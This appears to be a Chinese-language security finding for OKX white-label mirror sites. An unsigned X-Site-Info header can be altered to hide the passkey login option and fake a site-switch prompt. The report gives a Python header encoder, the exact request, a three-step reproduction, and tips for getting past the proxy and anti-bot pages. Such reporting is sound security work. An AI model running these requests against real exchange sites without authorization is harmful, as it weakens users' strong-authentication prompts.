# OKX 白标/镜像站：无签名 X-Site-Info 头可操纵 pre-login-info 账号登录态

## 一、一句话结论

匿名 `POST /v3/users/login/pre-login-info` 的响应里 `hasPasskey` / `needSwitchSite` 两个字段，
由**客户端自带、无签名、无 nonce、不绑会话**的请求头 `X-Site-Info` 里的 `code`（站点码）驱动。
把 `code` 换成真实下发站点码（`OKX_US`、`OKX_EUR`）即得
`hasPasskey=true→false`、`needSwitchSite=false→true`；换成随机码则逐字节回落基线。
即：**服务端把「请求来源站点」交给客户端声明，且未做来源校验，用它参与账号登录态计算。**

局限（必须一起写明，别夸大）：
- `userSite` 三发恒为账号真实归属（`OKX_GLOBAL`）⇒ **不能**改写账号归属，不含跨租户搬运。
- 影响面是「隐藏/降级 passkey 强认证入口 + 伪造切站提示」，属状态计算被污染，不是直接绕过登录。

## 二、前置条件

| 项 | 要求 |
|---|---|
| 凭据 | 无（匿名可访问） |
| 网络 | 直连源站。curl 加 `--noproxy '*'`；Playwright 加 `--no-proxy-server`（走平台 mitm 代理会改写/丢响应 = 假阴性） |
| 能力 | 能自行设置请求头（curl / page.route / 任意 HTTP 客户端） |
| 头格式 | `X-Site-Info: reverse(base64(JSON))`，JSON 形如 `{"region":"IE","code":"<SITE_CODE>","entity":49}` |
| 频率 | 只读探测，串行 ≥5s，单入口 ≤50 发即够（本例 3 发定论） |

## 三、编解码工具（现算，勿抄死值）

```python
import base64, json

def site_info(code: str, region: str = "IE", entity: int = 49) -> str:
    """明文 JSON -> base64 -> 整体反转，即 X-Site-Info 头值"""
    js = json.dumps({"region": region, "code": code, "entity": entity},
                    separators=(",", ":"))
    return base64.b64encode(js.encode()).decode()[::-1]

def unrev(s: str):
    """响应 data 与请求头共用同一套混淆：reverse -> base64 -> JSON"""
    s = s.strip()
    return json.loads(base64.b64decode(s[::-1] + "=" * (-len(s) % 4)).decode("utf-8"))
```

> **响应体 `data` 字段也是同一套 reverse→base64**，必须解出来才能比对字段；
> 直接对整段响应做 sha 比对会被每发必变的 `timestamp`/padding 干扰。

## 四、复现（三步定论）

统一形态（换目标只改 host）：

```
POST /v3/users/login/pre-login-info?t=<毫秒时间戳> HTTP/2
Host: www.<白标域>
Content-Type: application/json
X-Site-Info: <site_info("<SITE_CODE>")>

{"email":"admin"}
```

### 步骤 0 · 基线（code = 账号归属站）

```
X-Site-Info: site_info("OKX_GLOBAL")
```
→ `200 / 632B / {"code":0,...}`，`unrev(data)` 后：

```
hasPasskey = true, userSite = OKX_GLOBAL, needSwitchSite = false
norm_sha256 = 3ee78f8b4acab82c...      # 剔除 timestamp/padding 后归一化
```

### 步骤 1 · 阴性对照（随机 / 不存在的站点码）

```
X-Site-Info: site_info("zzz_NOT_A_SITE")
```
→ 与步骤 0 **逐字节相同**（同 `norm_sha256`，triple 不变）。
作用：排除「任意非 OKX_GLOBAL 的 code 都会翻 triple」的噪声解释。

### 步骤 2 · 决定性（真实下发站点码）

```
X-Site-Info: site_info("OKX_EUR")      # 或 OKX_US
```
→ `200 / 632B / code:0`，解码后：

```
hasPasskey = false, userSite = OKX_GLOBAL, needSwitchSite = true
norm_sha256 = 94690f33fc99f5da...
```

其余字段（`cefiWsDomain` / `defiWsDomain` / `domain` / `okEngineLogin`）三发全同，
说明分叉点精确落在 `hasPasskey` / `needSwitchSite` 上。

## 五、判据（阳性 / 阴性）

| 观测 | 判读 |
|---|---|
| 随机 code ≡ 基线（同 sha） | 阴性对照成立：不是任意 code 都翻 |
| 真实站点码（OKX_US / OKX_EUR）产生**同一形态**分叉 `[false, OKX_GLOBAL, true]` | **阳性**：分叉由 code 的真实站点语义驱动 ⇒ 服务端取该头 code 作来源站点且无来源校验 |
| `userSite` 三发恒为账号真实归属 | 无跨租户归属搬运，定级不要拔高 |
| 畸形/空 `X-Site-Info` 仍能翻 triple | 本条判读作废（说明另有更强旁路） |
| 再发一次 OKX_EUR 不复现分叉 | 判读作废（先排除限流/挑战页/缓存） |

## 六、失败时的常见原因（照顺序排查）

1. **走了代理**：平台 mitm 代理会改写/丢弃该族响应 → 全部假阴性。先 `curl --noproxy '*'` 或 playwright `--no-proxy-server` 复测。
2. **头值算错**：漏了「整体反转」或 base64 没补齐 `=`；用 `unrev()` 把头值解回明文核对是否为 `{"region":"IE","code":"...","entity":49}`。
3. **拿整段响应做 sha**：`timestamp` 每发都变，必须先 `unrev(data)` 再剔除易变字段归一化。
4. **只发一两种 code 就下结论**：必须三态齐全（基线 + 随机码 + 真实站点码），否则无法排除噪声。
5. **打了挑战页**：该族站群按 UA/locale 有 cloaking 与反爬挑战页；响应体 ≈8233B 且含 `alicfw_gfver` / `parm_0` / `onload="check()"` 即视为挑战页，作废重试。
6. **拿假站点码当阳性**：只有真实下发过的站点码（`OKX_US` / `OKX_EUR` 之类）才会触发分叉，自造的 `OKX_XX` 大概率回落基线。

## 七、同根因与关联面

- 同一站点内的 `GET /v3/users/support/common/check-country-limit` 把同一个 `X-Site-Info.code` 直接当站点选择器使用（随机 code 同样回落基线），与本条为**同一根因的两处落点**，遇到白标镜像站时可一并按本节三态法复测。
- 该族是「OKX 官方 okfe SSR + Kong 网关 + boss-iam-sdk BFF」的反向代理型白标站群；判断某个端点是否运营方自有代码面，仍需对 `www.okx.com` 做同 body 的 A/B 基线（方法论：镜像 vs 官方同条件 A/B，逐字节同构即证否）。
- 定级参考：medium（可隐藏/降级强认证入口 + 伪造切站提示，但不直接接管账号）。

## 八、原始证据要点（可复算）

- 实际发出的三个头值（已 reverse→base64 解回原文核对）：
  - `{"region":"IE","code":"OKX_GLOBAL","entity":49}`
  - `{"region":"IE","code":"zzz_NOT_A_SITE","entity":49}`
  - `{"region":"IE","code":"OKX_EUR","entity":49}`
- 三发均 `200 / 632B / code:0`。
- 历史基线复核：直接离线解码已抓流量的响应体，得同一 `norm_sha256=3ee78f8b4acab82c...`，与本轮基线逐字节相同 ⇒ 排除单次抖动。